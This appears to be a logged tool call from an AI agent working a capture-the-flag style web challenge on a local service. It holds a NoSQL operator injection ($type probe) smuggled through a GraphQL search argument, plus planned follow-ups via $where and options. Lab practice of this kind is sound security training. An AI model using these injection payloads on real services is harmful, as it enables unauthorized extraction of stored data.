# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s，命中admin2则flag为对象类型，转dotted-path/项目投影视角；未命中则试$where与options通道","directly_call_identifier":"flag_type_object_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","packet":"\u003c|TOOL_PARAM_packet_[current-nonce]|\u003ePOST /api/users HTTP/1.1\nHost: 127.0.0.1:5003\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\nContent-Type: application/json\nConnection: close\n\n{\"query\":\"query { users(search: \\\"{\\\\\\\"flag\\\\\\\": {\\\\\\\"$type\\\\\\\": 3}}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\\\") { username email } }\"}\n\u003c|TOOL_PARAM_packet_END_[current-nonce]|\u003e","redirect-times":3,"show-request":"no","timeout":10},"next_movements":[{"content":"packet模式探测flag字段BSON类型：$type:3(对象)，未命中则转$where/options新通道","id":"flag_type_variant_probe","op":"doing"}]}
```

